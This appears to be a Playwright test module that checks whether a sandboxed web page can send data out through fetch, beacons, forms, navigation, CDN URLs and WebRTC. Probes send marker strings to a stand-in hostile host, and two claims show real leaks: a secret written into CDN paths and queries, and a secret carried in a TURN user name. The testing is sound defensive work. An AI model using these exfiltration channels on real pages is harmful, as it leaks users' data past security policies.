// Group B: whether a page can send data out. Every "blocked" probe runs twice: in the sandboxed page,
// and in a control document with no policy, where it must reach the sink.

import { networkInterfaces } from "node:os";
import type { Frame, Page } from "playwright";
import { CONTROL, HOSTILE, type TestAsk, type World, check, claim, controlPage, newAsk, openBoard, pageFrame, probe, settle, shellState } from "./harness.ts";

let counter = 0;
const markers = (): { page: string; control: string } => ({ page: `pg${++counter}q`, control: `ct${counter}q` });
const violationsOf = (frame: Frame): Promise<string[]> => frame.evaluate(() => (window as any).violations as string[]);

interface Probe {
  readonly label: string;
  readonly name: string;
  readonly args: (marker: string) => unknown[];
}

const hostile = (path: string) => (marker: string) => [`https://${HOSTILE}/${path}?d=${marker}`];
/** A GET form replaces the query of its action, so the marker travels in the path. */
const inPath = (marker: string): unknown[] => [`https://${HOSTILE}/form/${marker}`];

/** Runs each probe in the page and in the control; the page must not reach the sink and the control must. */
async function blocked(world: World, frame: Frame, control: Page, probes: readonly Probe[], note: (line: string) => void): Promise<void> {
  for (const item of probes) {
    const marker = markers();
    const before = (await violationsOf(frame)).length;
    const inPage = await probe(frame, item.name, ...item.args(marker.page));
    const inControl = await probe(control, item.name, ...item.args(marker.control));
    await settle(250);
    const directive = (await violationsOf(frame)).slice(before).map((line) => line.split(" ")[0])[0];
    check(world.sink.seen(marker.control).length > 0, `${item.label}: the control did not reach the sink, so the probe proves nothing`);
    check(world.sink.seen(marker.page).length === 0, `${item.label}: the page reached the sink`);
    note(`${item.label}: page → ${inPage}${directive ? `, refused by ${directive}` : ""}; nothing at the sink. Control → ${inControl}; the sink saw it.`);
  }
}

async function freshProbeFrame(world: World, ask: TestAsk): Promise<{ board: Page; frame: Frame }> {
  const board = await openBoard(world, ask);
  return { board, frame: await pageFrame(board, "rollout") };
}

function lanAddress(): string | null {
  for (const list of Object.values(networkInterfaces())) {
    for (const item of list ?? []) if (item.family === "IPv4" && !item.internal) return item.address;
  }
  return null;
}

export async function outboundClaims(world: World): Promise<void> {
  const ask = newAsk(world, "outbound");
  const { board, frame } = await freshProbeFrame(world, ask);
  const control = await controlPage(world);

  await claim(world, "B1", "fetch, XMLHttpRequest, WebSocket, EventSource and sendBeacon reach no host", "holds", (note) =>
    blocked(world, frame, control, [
      { label: "fetch", name: "fetch", args: hostile("x") },
      { label: "XMLHttpRequest", name: "xhr", args: hostile("x") },
      { label: "WebSocket", name: "websocket", args: (marker) => [`wss://${HOSTILE}/ws?d=${marker}`] },
      { label: "EventSource", name: "eventsource", args: hostile("events") },
      { label: "sendBeacon", name: "beacon", args: hostile("beacon") },
    ], note));

  await claim(world, "B2", "Images, media, fonts, style sheets and scripts from another host are not requested", "holds", (note) =>
    blocked(world, frame, control, [
      { label: "img", name: "img", args: hostile("x.png") },
      { label: "video", name: "media", args: hostile("x.mp4") },
      { label: "link rel=stylesheet", name: "stylesheet", args: hostile("x.css") },
      { label: "script src", name: "script", args: hostile("x.js") },
      { label: "CSS url() and @font-face", name: "cssUrl", args: hostile("bg.png") },
      { label: "CSS @import", name: "cssImport", args: hostile("i.css") },
    ], note));

  await claim(world, "B3", "Nested frames that load an address, object, embed and workers are refused", "holds", async (note) => {
    await blocked(world, frame, control, [
      { label: "iframe src", name: "iframe", args: hostile("frame") },
      { label: "iframe srcdoc with an image", name: "iframeSrcdoc", args: hostile("x.png") },
      { label: "object", name: "object", args: hostile("object") },
      { label: "embed", name: "embed", args: hostile("embed") },
    ], note);
    const inPage = await probe(frame, "worker");
    const inControl = await probe(control, "worker");
    check(inControl === "ran" && inPage !== "ran", `worker: page ${inPage}, control ${inControl}`);
    const env = await probe(frame, "env");
    check(env.serviceWorker === false || env.origin === "null", "service worker");
    const nested = await probe(frame, "freshRealm", "srcdoc");
    check(nested.startsWith("a child frame ran script"), `srcdoc child: ${nested}`);
    note("A srcdoc or javascript: frame the page makes for itself does run: frame-src does not cover it. It inherits the page's policy and sandbox, so it can do nothing the page cannot (the image inside it was refused above).");
    note(`Worker from a blob: page → ${inPage}; control → ${inControl}. navigator.serviceWorker in the page: ${env.serviceWorker ? "present but unusable in an opaque origin" : "absent"}.`);
  });

  await claim(world, "B4", "Forms, popups, downloads, top navigation and modal dialogs are refused by the sandbox", "holds", async (note) => {
    const events: string[] = [];
    world.context.on("page", (opened) => events.push(`popup ${opened.url()}`));
    board.on("download", () => events.push("download"));
    board.on("dialog", (dialog) => (events.push("dialog"), void dialog.dismiss()));
    const boardUrl = board.url();
    const tried: [string, string, (marker: string) => unknown[]][] = [
      ["form.submit()", "form", inPath],
      ["form target=_blank", "form", (marker) => [...inPath(marker), "_blank"]],
      ["window.open", "popup", hostile("popup")],
      ["a target=_blank", "blankLink", hostile("blank")],
      ["a download", "download", () => []],
      ["top.location =", "topNavigation", hostile("top")],
      ["alert()", "modal", () => []],
    ];
    const pageMarkers: string[] = [];
    for (const [label, name, args] of tried) {
      const marker = markers().page;
      pageMarkers.push(marker);
      note(`${label} in the page → ${await probe(frame, name, ...args(marker))}`);
    }
    await settle(500);
    check(events.length === 0, `the sandboxed page caused: ${events.join(", ")}`);
    check(board.url() === boardUrl, "the top window navigated");
    check(pageMarkers.every((marker) => world.sink.seen(marker).length === 0), "a form, popup or navigation reached the sink");
    note("In the page: no popup, no download, no dialog, the top window did not move, nothing at the sink.");

    // Controls: the same probes, each in a fresh unsandboxed document.
    const run = async (name: string, args: (marker: string) => unknown[], holder = false): Promise<string> => {
      const marker = markers().control;
      const page = await world.context.newPage();
      page.on("download", () => events.push("download"));
      page.on("dialog", (dialog) => (events.push("dialog"), void dialog.dismiss()));
      await page.goto(`${CONTROL}/doc/${holder ? "holder" : "probe"}`);
      const target = holder ? page.frames()[1] : page;
      check(target, "control frame missing");
      await target.waitForFunction(() => (window as any).probes);
      await probe(target, name, ...args(marker)).catch(() => "navigated away");
      await settle(600);
      await page.close();
      return marker;
    };
    world.sink.serve("holder", '<!doctype html><title>holder</title><iframe src="/doc/probe"></iframe>');
    for (const [label, name, args, holder] of [["form.submit()", "form", inPath, false], ["window.open", "popup", hostile("popup"), false], ["a target=_blank", "blankLink", hostile("blank"), false], ["top.location =", "topNavigation", hostile("top"), true]] as const) {
      const marker = await run(name, args, holder);
      check(world.sink.seen(marker).length > 0, `control ${label}: did not reach the sink`);
    }
    await run("download", () => []);
    await run("modal", () => []);
    check(events.includes("download") && events.includes("dialog") && events.some((line) => line.startsWith("popup")), `control events: ${events.join(", ")}`);
    note("Controls (no sandbox): the form, the popup, the link and the top navigation each reached the sink; the download started; the dialog opened.");
    world.context.removeAllListeners("page");
  });

  await claim(world, "B5", "The frame cannot navigate itself away: the shell's frame-src stops it", "holds", async (note) => {
    world.sink.serve("sandboxed-holder", '<!doctype html><title>holder</title><iframe sandbox="allow-scripts" src="/doc/probe"></iframe>');
    for (const how of ["href", "replace", "assign", "open-self", "meta", "click", "data", "blob"]) {
      const marker = markers();
      const fresh = await freshProbeFrame(world, ask);
      await probe(fresh.frame, "navigate", how, `http://${HOSTILE}/leak?d=${marker.page}`).catch(() => "navigated away");
      await settle(300);
      const violation = (await shellState(fresh.board)).violations.find((line) => line.startsWith("frame-src"));
      const landed = fresh.board.frames()[1]?.url() ?? "";
      await fresh.board.close();

      const holder = await world.context.newPage();
      await holder.goto(`${CONTROL}/doc/sandboxed-holder`);
      const inner = holder.frames()[1];
      check(inner, "control frame missing");
      await inner.waitForFunction(() => (window as any).probes);
      await probe(inner, "navigate", how, `http://${HOSTILE}/leak?d=${marker.control}`).catch(() => "navigated away");
      await settle(500);
      await holder.close();

      check(world.sink.seen(marker.control).length > 0, `${how}: the control did not reach the sink`);
      check(world.sink.seen(marker.page).length === 0, `${how}: the page reached the sink`);
      check(violation, `${how}: the shell reported no frame-src violation`);
      note(`${how}: shell reported "${violation.slice(0, 60)}"; the frame shows ${landed.startsWith("chrome-error") ? "the browser's error page" : landed}; nothing at the sink. Control (sandboxed frame, parent without frame-src): the sink saw it.`);
    }
    const inside = await freshProbeFrame(world, ask);
    const seenBefore = world.server.requests.length;
    await probe(inside.frame, "navigate", "href", `${world.origin}/api/${ask.askId}/board?d=inside`).catch(() => "navigated away");
    await settle(300);
    const violation = (await shellState(inside.board)).violations.find((line) => line.startsWith("frame-src"));
    check(violation && !world.server.requests.slice(seenBefore).some((request) => request.path.startsWith("/api/")), "navigation to the shell's API was not stopped");
    note("To the shell's own origin outside /p/ (the API route): stopped by frame-src before any request reached the server.");
    await inside.board.close();
    const within = await freshProbeFrame(world, ask);
    const beforeWithin = world.server.requests.length;
    await probe(within.frame, "navigate", "href", `${world.origin}/p/not-a-ticket`).catch(() => "navigated away");
    await settle(300);
    const asked = world.server.requests.slice(beforeWithin).some((request) => request.path === "/p/not-a-ticket");
    const shown = within.board.frames()[1]?.url() ?? "";
    check(asked && shown.startsWith("chrome-error"), `inside /p/: asked ${asked}, frame shows ${shown}`);
    note("To another address under /p/: frame-src allows it, the server answers with its plain refusal, and the browser will not show that in a frame (frame-ancestors 'none'). A page can only ask for a ticket it does not have.");
    await within.board.close();
  });

  await claim(world, "B6", "A CDN address carries whatever path and query the page writes", "leak", async (note) => {
    const secret = "ANSWER-the-user-typed";
    const tries: [string, string, string][] = [
      ["script, query", "script", `https://cdn.jsdelivr.net/npm/any-package@1.0.0/index.js?d=${secret}-1`],
      ["script, path", "script", `https://unpkg.com/any-package@1.0.0/${secret}-2/index.js`],
      ["style sheet, query", "stylesheet", `https://cdnjs.cloudflare.com/ajax/libs/x/1.0.0/x.css?d=${secret}-3`],
      ["import(), query", "moduleImport", `https://unpkg.com/any-package@1.0.0/index.mjs?d=${secret}-4`],
      ["CSS font, query", "cssUrl", `https://cdn.jsdelivr.net/npm/any-font@1.0.0/font.woff2?d=${secret}-5`],
    ];
    for (const [label, name, url] of tries) {
      await probe(frame, name, url);
      await settle(200);
      const marker = /ANSWER-the-user-typed-\d/.exec(url)?.[0] ?? "";
      const hit = world.sink.seen(marker).find((candidate) => candidate.via === "https");
      if (name === "cssUrl") {
        note(`${label}: ${world.sink.seen(`${marker}&font`).length > 0 ? `the sink saw GET ${url}&font` : "not requested (the background image is refused by img-src; the font was not fetched)"}`);
        continue;
      }
      check(hit, `${label}: the sink did not see ${url}`);
      note(`${label}: the sink, standing in for ${hit.host}, saw GET ${hit.url}`);
    }
    note("What leaves is a GET to one of the three hosts: the page cannot read a reply from a host it does not load code from, and cannot choose any other host.");
  });

  await claim(world, "B7", "Side channels: resource hints, ping and WebRTC", "recorded", async (note) => {
    const outcome = (page: boolean, controlReached: boolean): string => (page ? "REACHES the network from the page" : controlReached ? "closed (the control reached the sink, the page did not)" : "not shown closed (neither the page nor the control reached the sink)");
    for (const [rel, as] of [["preconnect", ""], ["dns-prefetch", ""], ["prefetch", ""], ["preload", "script"], ["modulepreload", ""]] as const) {
      const marker = markers();
      await probe(frame, "hint", rel, `https://${marker.page}.${HOSTILE}/h.js?d=${marker.page}`, as);
      await probe(control, "hint", rel, `https://${marker.control}.${HOSTILE}/h.js?d=${marker.control}`, as);
      note(`link rel=${rel}: ${outcome(world.sink.seen(marker.page).length > 0, world.sink.seen(marker.control).length > 0)}`);
    }
    note("dns-prefetch asks only the resolver, which the spike's resolver rules replace: the spike cannot see it either way. Treat it as open.");
    const ping = markers();
    await probe(frame, "ping", `https://${HOSTILE}/ping?d=${ping.page}`);
    await probe(control, "ping", `https://${HOSTILE}/ping?d=${ping.control}`);
    await settle(300);
    note(`a ping: ${outcome(world.sink.seen(ping.page).length > 0, world.sink.seen(ping.control).length > 0)}`);

  });

  await claim(world, "B9", "WebRTC reaches a host the page names, whatever the policy says", "leak", async (note) => {
    const udp = (): number => world.sink.hits.filter((hit) => hit.via === "udp").length;
    const lan = lanAddress();
    for (const address of ["127.0.0.1", ...(lan ? [lan] : [])]) {
      const stun = `stun:${address}:${world.sink.udpPort}`;
      let before = udp();
      const controlResult = await probe(control, "webrtc", stun);
      const controlPackets = udp() - before;
      before = udp();
      const blockedResult = await probe(frame, "webrtc", stun);
      const blockedPackets = udp() - before;
      world.server.options.webrtcBlock = false;
      const open = await freshProbeFrame(world, ask);
      before = udp();
      const openResult = await probe(open.frame, "webrtc", stun);
      const openPackets = udp() - before;
      world.server.options.webrtcBlock = true;
      await open.board.close();
      check(controlPackets > 0, "control: no STUN packet arrived, so the probe proves nothing");
      check(blockedPackets > 0, "the page sent no STUN packet: the leak this claim expects did not happen; re-read the contract's network section");
      note(`STUN server at ${address === "127.0.0.1" ? "loopback" : "this machine's LAN address"}: control → ${controlResult}, ${controlPackets} packet(s); sandboxed page with connect-src 'none' and webrtc 'block' → ${blockedResult}, ${blockedPackets} packet(s); the same page without the directive → ${openResult}, ${openPackets} packet(s).`);
    }
    if (!lan) note("This machine has no LAN address: only loopback was tried.");
    const secret = "ANSWER-in-the-user-name";
    const result = await probe(frame, "webrtc", `turn:127.0.0.1:${world.sink.udpPort}?transport=udp`, secret);
    const carried = world.sink.hits.filter((hit) => hit.via === "udp" && hit.url.includes(secret));
    check(carried.length > 0, `TURN: the user name did not reach the sink (${result})`);
    note(`Data, not only packets: the sink answers a TURN request as any TURN server does (401, realm, nonce), and the page's next packet carries the user name it chose, "${secret}", in clear text (${carried.length} packet(s)).`);
    const realms: string[] = [];
    for (const kind of ["direct", "srcdoc", "javascript"]) realms.push(`${kind}: ${await probe(frame, "freshRealm", kind)}`);
    note(`Could the shell's server remove RTCPeerConnection before the page's script runs? Only if the page cannot get an untouched window. An empty iframe made by the page → ${realms.join("; ")}.`);
    const warned = world.consoleLines.find((line) => line.includes("directive 'webrtc'"));
    check(warned, "Chromium did not complain about the webrtc directive: it may now be implemented; re-run and re-read the contract");
    note(`Chromium's console on every page load: "${warned}"`);
    note("Measured in Chromium only. Not measured here: the host name of a STUN or TURN server also reaches the resolver (the spike's resolver rules hide DNS), and Firefox and WebKit, which have open bugs for the same directive.");
  });

  await claim(world, "B8", "A request to a CDN carries no Referer", "holds", async (note) => {
    const delivery = await pageFrame(board, "guarantee");
    await settle(300);
    const loaded: string[] = await delivery.evaluate(() => (globalThis as any).__loaded ?? []);
    const hit = world.sink.hits.findLast((candidate) => candidate.url.includes("spike-lib@1.0.0") && candidate.via === "https");
    check(loaded.length > 0 && hit, "the real page's CDN script did not load");
    check(hit.headers.referer === undefined, `Referer: ${hit.headers.referer}`);
    const marker = markers().control;
    await probe(control, "script", `https://cdn.jsdelivr.net/npm/x@1/x.js?d=${marker}`);
    const controlHit = world.sink.seen(marker).find((candidate) => candidate.via === "https");
    check(controlHit?.headers.referer, "control: a default-policy document should send a Referer");
    note(`The real page's script from ${hit.host} loaded and ran; the request had no Referer and Origin "${hit.headers.origin ?? "absent"}". Control (default referrer policy): Referer "${controlHit.headers.referer}".`);
  });

  await control.close();
  await board.close();
}
